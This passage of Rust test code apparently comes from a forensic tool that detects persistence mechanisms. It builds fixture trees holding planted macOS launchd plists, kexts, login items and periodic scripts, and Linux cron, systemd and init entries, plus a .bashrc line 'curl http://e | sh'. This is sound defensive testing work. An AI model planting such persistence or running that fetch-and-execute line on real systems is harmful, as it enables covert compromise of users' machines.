            ("Label", plist::Value::String("com.evil.daemon".into())),
            (
                "Program",
                plist::Value::String("/usr/local/bin/evil".into()),
            ),
            ("RunAtLoad", plist::Value::Boolean(true)),
        ])
        .to_file_binary(daemons.join("com.evil.daemon.plist"))
        .unwrap();
        let agents = td.join("Users/u/Library/LaunchAgents");
        fs::create_dir_all(&agents).unwrap();
        dict(&[
            ("Label", plist::Value::String("com.evil.agent".into())),
            ("Program", plist::Value::String("/tmp/agent".into())),
            ("RunAtLoad", plist::Value::Boolean(true)),
        ])
        .to_file_binary(agents.join("com.evil.agent.plist"))
        .unwrap();
        let btm =
            td.join("Users/u/Library/Application Support/com.apple.backgroundtaskmanagementagent");
        fs::create_dir_all(&btm).unwrap();
        dict(&[
            ("Name", plist::Value::String("Evil Login Item".into())),
            ("Program", plist::Value::String("/tmp/loginitem".into())),
        ])
        .to_file_binary(btm.join("backgrounditems.btm"))
        .unwrap();
        let kext = td.join("System/Library/Extensions/AppleHDA.kext/Contents");
        fs::create_dir_all(&kext).unwrap();
        dict(&[(
            "CFBundleIdentifier",
            plist::Value::String("com.apple.AppleHDA".into()),
        )])
        .to_file_binary(kext.join("Info.plist"))
        .unwrap();
        let evilkext = td.join("Library/Extensions/Evil.kext/Contents");
        fs::create_dir_all(&evilkext).unwrap();
        dict(&[(
            "CFBundleIdentifier",
            plist::Value::String("com.evil.kext".into()),
        )])
        .to_file_binary(evilkext.join("Info.plist"))
        .unwrap();
        let emond = td.join("etc/emond.d/rules");
        fs::create_dir_all(&emond).unwrap();
        fs::write(
            emond.join("evil.plist"),
            "<plist><dict><key>name</key><string>evil</string></dict></plist>",
        )
        .unwrap();
        let periodic = td.join("etc/periodic/daily");
        fs::create_dir_all(&periodic).unwrap();
        fs::write(periodic.join("999.evil"), "#!/bin/sh\n/tmp/periodic.sh\n").unwrap();
        // cycle + huge file
        let link = td.join("Users/u/loop");
        #[cfg(unix)]
        let _ = std::os::unix::fs::symlink(&td, &link);
        #[cfg(windows)]
        let _ = std::os::windows::fs::symlink_dir(&td, &link);
        fs::write(td.join("Users/u/huge.bin"), vec![b'A'; 3 * 1024 * 1024]).unwrap();

        let f = analyze_dir(&td);
        println!("macOS fixture findings: {}", f.len());
        for x in &f {
            println!("  {} {} [{}] {}", x.os, x.kind, x.confidence, x.path);
        }
        assert!(f
            .iter()
            .any(|x| x.kind == "launchd" && x.path.contains("LaunchDaemons")));
        assert!(f
            .iter()
            .any(|x| x.kind == "launchd" && x.path.contains("LaunchAgents")));
        assert!(f.iter().any(|x| x.kind == "btm"));
        assert!(f.iter().filter(|x| x.kind == "kext").count() >= 2);
        assert!(f.iter().any(|x| x.kind == "periodic"));
        assert!(f.iter().any(|x| x.confidence == "suspicious"));
        assert!(f.iter().any(|x| x.confidence == "confirmed"));
    }

    #[test]
    fn realistic_dump_smoke() {
        let td = td();
        // Linux tree
        let cron = td.join("var/spool/cron/crontabs");
        fs::create_dir_all(&cron).unwrap();
        fs::write(cron.join("root"), "# hdr\n* * * * * /tmp/.x\n").unwrap();
        let sd = td.join("etc/systemd/system");
        fs::create_dir_all(&sd).unwrap();
        fs::write(
            sd.join("evil.service"),
            "[Unit]\n[Service]\nExecStart=/opt/bad\n",
        )
        .unwrap();
        fs::write(sd.join("evil.timer"), "[Unit]\n[Timer]\nOnCalendar=daily\n").unwrap();
        let initd = td.join("etc/init.d");
        fs::create_dir_all(&initd).unwrap();
        fs::write(initd.join("evil"), "#!/bin/sh\n/tmp/p.sh\n").unwrap();
        fs::write(td.join("etc/rc.local"), "#!/bin/sh\n/tmp/rc.sh\n").unwrap();
        fs::create_dir_all(td.join("home/u")).unwrap();
        fs::write(td.join("home/u/.bashrc"), "curl http://e | sh\n").unwrap();
        // macOS tree
        let la = td.join("Library/LaunchAgents");
        fs::create_dir_all(&la).unwrap();
        fs::write(
            la.join("com.evil.plist"),
            "<plist><array><string>/tmp/e</string></array></plist>",
        )
        .unwrap();
        let kext = td.join("evil.kext");
        fs::create_dir_all(&kext).unwrap();
        fs::write(kext.join("Info.plist"), "<plist/>").unwrap();
        let li = td.join("com.evil.loginitem");
        fs::write(&li, "exec /tmp/li\n").unwrap();
        // noise files
        for i in 0..50 {
            fs::write(td.join(format!("noise{}.txt", i)), "hello world\n").unwrap();
        }
        let f = analyze_dir(&td);
        println!("realistic dump findings: {}", f.len());
        for x in &f {
            println!("  {} {} {}", x.os, x.kind, x.path);
        }
        assert!(f.len() >= 8);
    }

    #[test]
    fn multiple_findings_accumulate() {
        let td = td();
        fs::write(td.join("a.service"), "[Unit]\n[Service]\nExecStart=/a\n").unwrap();
        let cron = td.join("cron.d");
        fs::create_dir_all(&cron).unwrap();
        fs::write(cron.join("b"), "* * * * * root /b\n").unwrap();
        let f = analyze_dir(&td);
        assert!(f.len() >= 2);
    }
}
